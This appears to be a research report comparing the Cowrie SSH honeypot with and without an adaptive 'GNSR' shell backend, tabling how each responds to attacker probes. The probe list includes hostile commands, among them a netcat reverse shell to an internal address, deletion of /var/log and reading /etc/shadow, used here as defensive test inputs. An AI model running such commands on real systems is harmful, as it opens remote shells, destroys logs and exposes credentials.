# Task 4.11 — Cowrie alone vs Cowrie + GNSR

Generated: 2026-10-10T20:18:20+00:00

Task 4.9 compared two **different systems**. This compares one system with one
variable changed: both endpoints are Cowrie — same version, same SSH transport, same
emulated filesystem, same prompt, same event log. The only difference is the shell
backend (`HoneyPotShell` vs `GNSRSessionShell`, installed via
`src/gnsr/honeypot/cowrie_backend.py`).

## Headline

| endpoint | port | adapts to context |
|---|---|---|
| stock Cowrie | 2223 | 0% |
| **Cowrie + GNSR** | 2224 | **60%** |

## The same probe, both endpoints

| case | probe | stock Cowrie | Cowrie + GNSR |
|---|---|---|---|
| credential access | `cat /etc/shadow` | root:$6$4aOmWdpJ$/kyPOik9rR0kSLyABIYNXgg/Uq… | cat: /etc/shadow: Permission denied |
| network path | `ip route` | -bash: ip: command not found | default via 10.0.0.1 dev eth0 |
| persistence hook | `systemctl status backup-agent` | -bash: systemctl: command not found | backup-agent.service - nightly backup agent… |
| lateral movement | `cat /root/internal_hosts.txt` | cat: /root/internal_hosts.txt: No such file… | 10.0.4.8 fileserver ⏎ 10.0.4.12 db-staging |
| discovery surface | `ls -la` | drwx------ 1 root root 4096 2024-06-12 00:0… | .bashrc  .profile  services.txt  system-inf… |

## Repertoire, side by side

| command | stock Cowrie | Cowrie + GNSR |
|---|---|---|
| `whoami` | root | root |
| `id` | uid=0(root) gid=0(root) groups=0(root) | uid=0(root) gid=0(root) groups=0(root) |
| `uname -a` | Linux web-01 6.1.0-21-amd64 #1 SMP PREEMPT_DYNAMIC Debi… | Linux web-01 5.15.0-1031-azure #39-Ubuntu SMP x86_64 GN… |
| `ls -la` | drwx------ 1 root root 4096 2024-06-12 00:00 . ⏎ drwxr-… | .bashrc  .profile  services.txt  system-info.txt  users… |
| `cat /etc/passwd` | root:x:0:0:root:/root:/bin/bash ⏎ daemon:x:1:1:daemon:/… | root:x:0:0:root:/root:/bin/bash ⏎ www-data:x:33:33:www-… |
| `cat /etc/shadow` | root:$6$4aOmWdpJ$/kyPOik9rR0kSLyABIYNXgg/UqlWX3c1eIaovO… | cat: /etc/shadow: Permission denied |
| `sudo -l` | sudo: illegal option -- l ⏎ sudo: Only one of the -e, -… | User root may run the following commands on web-01: ⏎ (… |
| `ps aux` |  | PID TTY          TIME CMD ⏎ 1 ?        00:00:01 init ⏎ … |
| `ip route` | -bash: ip: command not found | default via 10.0.0.1 dev eth0 |
| `systemctl status backup-agent` | -bash: systemctl: command not found | backup-agent.service - nightly backup agent ⏎ Loaded: l… |
| `cat /root/internal_hosts.txt` | cat: /root/internal_hosts.txt: No such file or directory | 10.0.4.8 fileserver ⏎ 10.0.4.12 db-staging |
| `nc -e /bin/sh 10.0.4.8 4444` | nc: invalid option -- 'e' ⏎ usage: nc [-46CDdFhklNnrStU… | Connecting to 10.0.4.8... ⏎ Connection established (sim… |
| `rm -rf /var/log` |  | rm: operation recorded in simulated shell; no filesyste… |

## What this shows

- The adaptive endpoint answers from the GNSR policy, not from Cowrie's honeyfs:
  `cat /etc/shadow` returns `Permission denied` where stock Cowrie serves a fake hash
  immediately, and `nc -e /bin/sh ...` returns a fabricated `Connection established`
  where stock Cowrie returns `nc: invalid option -- 'e'`.
- The adaptive endpoint reports intent and the policy decision on `[intent]` and
  `[defender]` lines. Stock Cowrie has no counterpart — it does not classify.
- Everything else is untouched Cowrie. That is the point: this is a shell backend
  swap, not a fork, so the comparison cannot be dismissed as "the filesystem differed".

## Limitations

- The GNSR shell **replaces** Cowrie's command dispatch rather than advising it, so the
  emulated filesystem Cowrie ships is not used on that endpoint. The comparison is of
  policy, not of filesystem fidelity — stock Cowrie remains the richer filesystem.
- One scripted repertoire and one hand-chosen priming sequence per case. The adaptation
  figure is illustrative, not a benchmark.
- The deny-then-lure sequence does not fire on every run, because it depends on the
  session intent, which Task 4.10 measured as the weak signal.
